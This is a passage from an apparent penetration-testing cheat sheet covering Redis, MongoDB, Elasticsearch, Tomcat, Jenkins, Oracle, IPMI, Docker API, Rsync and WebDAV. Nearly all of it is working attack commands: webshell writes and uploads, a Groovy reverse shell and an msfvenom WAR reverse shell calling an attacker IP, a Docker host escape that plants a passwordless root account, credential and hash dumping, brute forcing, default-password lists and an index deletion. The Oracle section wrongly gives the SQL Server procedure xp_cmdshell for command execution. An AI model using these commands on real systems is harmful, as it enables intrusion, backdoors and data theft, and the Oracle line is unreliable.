> redis-cli -h <IP> SET webshell "<?php system(\$_GET['cmd']); ?>"
> redis-cli -h <IP> CONFIG SET dir /var/www/html
> redis-cli -h <IP> CONFIG SET dbfilename shell.php
> redis-cli -h <IP> BGSAVE
> ```

> [!CHECK] 🎯 What to look for
> Unauthenticated access, `CONFIG SET` writable, SSH key injection path, cron/webshell RCE paths, sensitive data in keys (sessions, tokens, credentials).

### 📂 MongoDB – Port 27017 / 27018

> [!EXAMPLE] MongoDB Enumeration
> ```bash
> # Connect without authentication (very common misconfiguration)
> mongosh --host <IP> --port 27017
> mongo --host <IP> --port 27017          # Older client
> 
> # Nmap enumeration
> nmap -p 27017 --script mongodb-info,mongodb-databases <IP>
> 
> # Authenticated connection
> mongosh --host <IP> -u <user> -p <pass> --authenticationDatabase admin
> ```
> ```javascript
> // Inside MongoDB shell
> show dbs                                  // List all databases
> use <database>                            // Switch to database
> show collections                          // List tables/collections
> db.<collection>.find()                    // Dump all documents
> db.<collection>.find().limit(5)           // Limit output
> db.<collection>.count()                   // Count documents
> db.getUsers()                             // List users (admin DB)
> db.adminCommand({listDatabases:1})
> 
> // Common databases to check
> use admin
> db.system.users.find()                    // All users with password hashes
> use config
> use local
> 
> // Search for credentials
> db.<collection>.find({}, {password:1, username:1, email:1})
> db.<collection>.find({$where: "this.password != ''"})
> 
> // Check version for known CVEs
> db.version()
> ```

> [!CHECK] 🎯 What to look for
> No authentication required (critical), admin database accessible, user credentials exposed, sensitive application data.

### 📂 Elasticsearch – Ports 9200 / 9300

> [!EXAMPLE] Elasticsearch Enumeration
> ```bash
> # Unauthenticated access check (extremely common)
> curl -s http://<IP>:9200/                              # Cluster info
> curl -s http://<IP>:9200/_cat/indices?v               # List all indices
> curl -s http://<IP>:9200/_cat/nodes?v                 # Node info
> curl -s http://<IP>:9200/_cluster/health?pretty       # Cluster health
> curl -s http://<IP>:9200/_cat/aliases?v               # Aliases
> curl -s http://<IP>:9200/_nodes?pretty                # Full node config
> 
> # Read index data
> curl -s http://<IP>:9200/<index_name>/_search?pretty
> curl -s http://<IP>:9200/<index_name>/_search?q=password&pretty
> curl -s http://<IP>:9200/<index>/_search -d '{"query":{"match_all":{}}}' -H 'Content-Type: application/json'
> 
> # Search for sensitive data
> curl -s "http://<IP>:9200/_search?q=password&pretty"
> curl -s "http://<IP>:9200/_search?q=email&pretty"
> curl -s "http://<IP>:9200/_search?q=ssn&pretty"
> 
> # Delete index (destructive – only if explicitly in scope)
> curl -X DELETE http://<IP>:9200/<index_name>
> 
> # Nmap
> nmap -p 9200 --script http-elasticsearch-info <IP>
> ```

> [!CHECK] 🎯 What to look for
> No authentication (default), PII/credentials in indices, internal infrastructure info in cluster settings, version exposing CVEs (e.g., CVE-2014-3120 RCE).

### 📂 Apache Tomcat – Ports 8080 / 8443 / 8009

> [!EXAMPLE] Tomcat Enumeration & Exploitation
> ```bash
> # Fingerprint and enumerate
> curl -s http://<IP>:8080/
> curl -s http://<IP>:8080/manager/html       # Manager web app (needs auth)
> curl -s http://<IP>:8080/host-manager/html  # Host manager
> nmap -p 8080 --script http-tomcat-cve-2017-12617 <IP>   # Path traversal CVE
> 
> # Default credentials to always try (very commonly left unchanged!)
> # admin:admin, admin:password, tomcat:tomcat, tomcat:s3cr3t, admin:tomcat
> curl -u admin:admin http://<IP>:8080/manager/html
> curl -u tomcat:tomcat http://<IP>:8080/manager/html
> 
> # Metasploit Tomcat manager brute force
> use auxiliary/scanner/http/tomcat_mgr_login
> set RHOSTS <IP>
> set RPORT 8080
> 
> # Apache JServ Protocol (AJP) – Port 8009 – Ghostcat CVE-2020-1938
> nmap -p 8009 --script ajp-headers <IP>
> use auxiliary/admin/http/tomcat_ghostcat    # Read arbitrary files
> 
> # Check for CVE-2017-12617 (JSP upload via PUT)
> curl -X PUT "http://<IP>:8080/shell.jsp/" -d "<%Runtime.getRuntime().exec(request.getParameter(\"cmd\"));%>"
> ```

> [!EXAMPLE] Tomcat WAR Deployment (RCE)
> ```bash
> # If manager access gained → deploy WAR reverse shell
> # Generate WAR payload
> msfvenom -p java/shell_reverse_tcp LHOST=<ATTACKER-IP> LPORT=4444 -f war -o shell.war
> 
> # Deploy via curl (authenticated)
> curl -u admin:admin -T shell.war "http://<IP>:8080/manager/text/deploy?path=/shell&update=true"
> # Trigger shell
> curl http://<IP>:8080/shell/
> 
> # Deploy via Metasploit
> use exploit/multi/http/tomcat_mgr_upload
> set HttpUsername admin
> set HttpPassword admin
> ```

> [!CHECK] 🎯 What to look for
> Default credentials on `/manager`, Ghostcat AJP (CVE-2020-1938), PUT method enabled (CVE-2017-12617), old Tomcat versions with known RCE.

### 📂 Jenkins – Port 8080 / 50000

> [!EXAMPLE] Jenkins Enumeration & RCE
> ```bash
> # Fingerprint Jenkins
> curl -sI http://<IP>:8080/
> curl -s http://<IP>:8080/login
> 
> # Check for unauthenticated access
> curl -s http://<IP>:8080/api/json?pretty=true         # Unauthenticated API
> curl -s http://<IP>:8080/asynchPeople/                # List users
> curl -s http://<IP>:8080/systemInfo                   # System info (needs auth)
> 
> # Brute force Jenkins login
> hydra -L users.txt -P /usr/share/wordlists/rockyou.txt http-form-post \
>   "<IP>:8080/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username" -t 10
> 
> # Metasploit Jenkins scanner
> use auxiliary/scanner/http/jenkins_login
> 
> # Metasploit Jenkins Groovy RCE
> use exploit/multi/http/jenkins_script_console
> set RHOST <IP>
> set RPORT 8080
> 
> # Check Jenkins CLI for unauthenticated access
> java -jar jenkins-cli.jar -s http://<IP>:8080 help 2>&1
> ```

> [!EXAMPLE] Groovy Script Console RCE
> ```groovy
> // If admin access gained → RCE via Script Console (Groovy)
> // Navigate to: Manage Jenkins → Script Console
> 
> // Linux Groovy reverse shell:
> String host="<ATTACKER-IP>"; int port=4444;
> String cmd="/bin/bash"; Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
> Socket s=new Socket(host,port); InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
> OutputStream po=p.getOutputStream(),so=s.getOutputStream();
> while(!s.isClosed()){ while(pi.available()>0)so.write(pi.read()); while(pe.available()>0)so.write(pe.read());
> while(si.available()>0)po.write(si.read()); so.flush();po.flush(); Thread.sleep(50); }p.destroy();s.close();
> 
> // Windows Groovy shell
> cmd = "cmd.exe /c whoami"
> def proc = cmd.execute()
> println proc.text
> ```

> [!CHECK] 🎯 What to look for
> Unauthenticated API access, default/weak credentials, Script Console accessible (= instant RCE via Groovy), stored credentials in Jenkins credential store, JNLP agent port 50000 accessible.

### 📂 Oracle Database – Port 1521

> [!EXAMPLE] Oracle Enumeration & Exploitation
> ```bash
> # Nmap enumeration
> nmap -p 1521 --script oracle-tns-version <IP>
> nmap -p 1521 --script oracle-sid-brute <IP>            # Brute force SID names
> 
> # odat (Oracle Database Attacking Tool) – comprehensive
> odat all -s <IP> -p 1521                               # Run all checks
> odat sidguesser -s <IP> -p 1521                        # Guess SID
> odat passwordguesser -s <IP> -p 1521 -d <SID>         # Guess passwords
> odat utlfile -s <IP> -p 1521 -U <user> -P <pass> -d <SID> --getFile /etc/passwd /tmp/passwd
> 
> # Common SIDs to try: ORCL, XE, DB, PROD, TEST, ORACLE, ORA
> # Common credentials: sys:sys, system:oracle, system:manager, scott:tiger, dbsnmp:dbsnmp
> 
> # sqlplus connection
> sqlplus <user>/<pass>@<IP>:1521/<SID>
> sqlplus system/oracle@<IP>:1521/ORCL
> 
> # Metasploit
> use auxiliary/scanner/oracle/tnslsnr_version
> use auxiliary/scanner/oracle/sid_brute
> use auxiliary/admin/oracle/login
> ```
> ```sql
> -- Inside sqlplus
> SELECT * FROM v$version;                   -- Database version
> SELECT * FROM dba_users;                   -- All users
> SELECT name FROM v$database;               -- Database name
> SELECT username,password FROM dba_users;   -- Hashed passwords
> EXEC xp_cmdshell('whoami');                -- RCE if Java enabled
> ```

> [!CHECK] 🎯 What to look for
> Default credentials (system/oracle, scott/tiger), SID enumeration, Java stored procedures enabling OS command execution, world-readable audit logs.

### 📂 IPMI – Port 623 (UDP)

> [!EXAMPLE] IPMI Enumeration & Exploitation
> ```bash
> # IPMI (Intelligent Platform Management Interface) – remote server management
> # Allows power on/off, console access, hardware monitoring
> nmap -sU -p 623 --script ipmi-version <IP>
> nmap -sU -p 623 --script ipmi-cipher-zero <IP>    # Check for cipher zero auth bypass
> 
> # Metasploit IPMI enumeration + hash dump
> use auxiliary/scanner/ipmi/ipmi_version
> use auxiliary/scanner/ipmi/ipmi_dumphashes          # Dump RAKP hashes (no auth needed!)
> set RHOSTS <IP>
> run
> 
> # Crack IPMI hashes (mode 7300)
> hashcat -m 7300 ipmi_hashes.txt /usr/share/wordlists/rockyou.txt
> 
> # Cipher Zero authentication bypass (admin access without credentials)
> use auxiliary/scanner/ipmi/ipmi_cipher_zero
> # If vulnerable, use ipmitool to change admin password:
> ipmitool -I lanplus -H <IP> -U admin -P "" -C 0 user set password 2 newpassword
> 
> # ipmitool usage
> ipmitool -I lanplus -H <IP> -U admin -P <pass> user list
> ipmitool -I lanplus -H <IP> -U admin -P <pass> sol activate    # Serial-over-LAN console
> ```

> [!CHECK] 🎯 What to look for
> Cipher zero authentication bypass (critical), RAKP hash dumping (allows offline cracking), default credentials (admin:admin, ADMIN:ADMIN, root:calvin for Dell iDRAC).

### 📂 Docker API – Port 2375 / 2376

> [!EXAMPLE] Docker API Enumeration & Host Escape
> ```bash
> # Check for unauthenticated Docker API (critical - = root on host)
> curl http://<IP>:2375/version
> curl http://<IP>:2375/containers/json         # List running containers
> curl http://<IP>:2375/images/json             # List images
> 
> # Docker client against remote unauthenticated API
> docker -H tcp://<IP>:2375 version
> docker -H tcp://<IP>:2375 ps -a
> docker -H tcp://<IP>:2375 images
> 
> # Nmap
> nmap -p 2375,2376 --script docker-version <IP>
> ```

> [!EXAMPLE] Docker Host Escape & Persistence
> ```bash
> # Escape to host filesystem via container with volume mount
> docker -H tcp://<IP>:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh
> # Now you have root access to the host filesystem!
> 
> # Create persistent root backdoor via Docker
> docker -H tcp://<IP>:2375 run -v /:/mnt --rm alpine \
>   sh -c "echo 'root2::0:0:root:/root:/bin/bash' >> /mnt/etc/passwd"
> 
> # Read host SSH keys
> docker -H tcp://<IP>:2375 run -v /:/mnt --rm alpine cat /mnt/root/.ssh/id_rsa
> ```

> [!CHECK] 🎯 What to look for
> Unauthenticated API (= instant root via volume mount), TLS not configured on port 2376, sensitive data in container env vars/images.

### 📂 Memcached – Port 11211

> [!EXAMPLE] Memcached Enumeration
> ```bash
> # Connect (no authentication by default)
> nc -nv <IP> 11211
> telnet <IP> 11211
> 
> # Nmap
> nmap -p 11211 --script memcached-info <IP>
> ```
> ```text
> # Inside memcached session
> stats                    # Server statistics and version
> stats items              # Slab class statistics
> stats slabs              # Memory allocation info
> 
> # Dump all cached keys (version dependent)
> stats items              # Get slab IDs
> stats cachedump <slab_id> 100   # Dump up to 100 keys from slab
> # Example: stats cachedump 1 100
> 
> # Get value of specific key
> get <key>
> ```

> [!CHECK] 🎯 What to look for
> No authentication (standard - but still check for sensitive cached data), session tokens, plaintext credentials, PII in cache.

### 📂 Rsync – Port 873

> [!EXAMPLE] Rsync Enumeration & Exploitation
> ```bash
> # List available modules (shares) - no auth needed
> rsync rsync://<IP>/
> rsync --list-only rsync://<IP>/
> 
> # List files in a module
> rsync --list-only rsync://<IP>/<module>/
> rsync --list-only rsync://<IP>/<module>/path/
> 
> # Download files (if readable)
> rsync -av rsync://<IP>/<module>/ ./local_copy/
> 
> # Upload files (if writable - can plant web shells or SSH keys)
> rsync shell.php rsync://<IP>/<module>/var/www/html/shell.php
> 
> # Nmap
> nmap -p 873 --script rsync-list-modules <IP>
> 
> # Authenticated rsync
> rsync -av --password-file=pass.txt rsync://<user>@<IP>/<module>/ ./
> ```

> [!CHECK] 🎯 What to look for
> Unauthenticated module access, writable modules (plant SSH keys or web shells), sensitive files (backups, configs, SSH keys), source code exposure.

### 📂 IIS / WebDAV – Port 80 / 443

> [!EXAMPLE] WebDAV Enumeration & Exploitation
> ```bash
> # Check if WebDAV is enabled
> nmap -p 80,443 --script http-webdav-scan <IP>
> curl -X OPTIONS http://<IP>/ -v | grep Allow
> 
> # davtest – test WebDAV write permissions
> davtest -url http://<IP>/webdav/
> davtest -url http://<IP>/ -auth user:pass
> 
> # cadaver – WebDAV client
> cadaver http://<IP>/webdav/
> # dav:!> ls                    # List files
> # dav:!> put shell.aspx        # Upload file
> # dav:!> get web.config        # Download file
> 
> # If MOVE allowed – bypass extension restrictions (rename after upload)
> curl -X PUT http://<IP>/shell.txt --data-binary @shell.aspx -u user:pass
> curl -X MOVE --header "Destination:http://<IP>/shell.aspx" http://<IP>/shell.txt -u user:pass
> ```

> [!EXAMPLE] IIS Short Filename Disclosure
> ```bash
> # IIS short filename disclosure (CVE-2010-2730)
> # Reveals 8.3 filenames via ~1 pattern
> curl "http://<IP>/*~1*/.aspx"           # Returns 404 if vulnerable
> 
> # Tool: IIS-ShortName-Scanner
> java -jar iis_shortname_scanner.jar 2 10 http://<IP>/
> ```

> [!CHECK] 🎯 What to look for
> WebDAV with PUT enabled (file upload), MOVE method for extension bypass, IIS short name disclosure, anonymous write access, NTLM authentication exposing domain info.